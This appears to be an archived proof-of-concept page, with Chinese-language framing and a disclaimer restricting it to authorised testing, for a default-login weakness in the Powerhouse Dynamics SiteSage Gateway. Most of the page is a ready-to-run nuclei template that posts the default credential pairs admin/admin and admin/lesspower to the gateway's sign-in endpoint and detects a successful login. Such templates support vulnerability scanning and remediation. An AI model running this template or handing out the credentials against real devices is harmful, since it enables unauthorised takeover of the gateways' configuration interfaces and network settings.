---
title: 'sitesage-default-login: Powerhouse Dynamics SiteSage Gateway - Default Login'
cve: ''
severity: 高危
type: ''
vendor: powerhousedynamics
product: sitesage_gateway
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sitesage/sitesage-default-login.yaml
biupoc_url: https://poc.biu.life/ti/0QoNWt5HeM_uUR2wFqsnG1qI02wAbmOKHMTBM6ZHnBuuUmr8jJeGNsPOCdAEZEsD__N8YrtXeWfgQdRadj2Hg1JcbdX612bYKxQbKf5kRCsFRElpqHoBx1B5JAE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sitesage/sitesage-default-login.yaml
---

# sitesage-default-login: Powerhouse Dynamics SiteSage Gateway - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0QoNWt5HeM_uUR2wFqsnG1qI02wAbmOKHMTBM6ZHnBuuUmr8jJeGNsPOCdAEZEsD__N8YrtXeWfgQdRadj2Hg1JcbdX612bYKxQbKf5kRCsFRElpqHoBx1B5JAE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sitesage_gateway
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

SiteSage gateways may retain default credentials for their local configuration interface.This template checks known administrator credential pairs for a successful sign-in response.

## PoC

```yaml
id: sitesage-default-login

info:
  name: Powerhouse Dynamics SiteSage Gateway - Default Login
  author: mr-pmillz
  severity: high
  description: |
    SiteSage gateways may retain default credentials for their local configuration interface.
    This template checks known administrator credential pairs for a successful sign-in response.
  impact: |
    An attacker can access the gateway's configuration interface and modify its network settings.
  remediation: |
    Change the gateway's default credentials where supported and restrict access to its local configuration interface to trusted administrators.
  reference:
    - https://www.powerwisesystems.com/blog/sitesage-gateway-and-wireless-networks/
    - https://powerhousedynamics.com/wiki/18712-2/customer-support-knowledge-base-directory/powerhouse-dynamics-equipment/gateways-and-secure-access-points-sap/gateway-wi-fi-setup/
  classification:
    cwe-id: CWE-1392
  metadata:
    vendor: powerhousedynamics
    product: sitesage_gateway
  tags: default-login,powerhousedynamics,sitesage,gateway,wireless

http:
  - raw:
      - |
        POST /cgi-bin/set_username_password HTTP/1.1
        Host: {{Hostname}}
        Cache-Control: max-age=0
        Origin: http://{{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: http://{{Hostname}}/
        Connection: keep-alive

        username={{username}}&password={{password}}

    payloads:
      username:
        - admin
        - admin
      password:
        - admin
        - lesspower
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'User Signed In'

      - type: status
        status:
          - 303
# digest: 4a0a0047304502202ae26471f48f7cbabe6b0eb6546f3bbfd7e78d27e93173897a939968ab67d69c022100a9216d88944ab101f14dc9178df11c4eaa978738e26992a021f07798fadc53f8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sitesage-default-login-powerhouse-dynamics-sitesage-gateway-default-login.yaml`](../../pocs/2026/2026_sitesage-default-login-powerhouse-dynamics-sitesage-gateway-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sitesage/sitesage-default-login.yaml
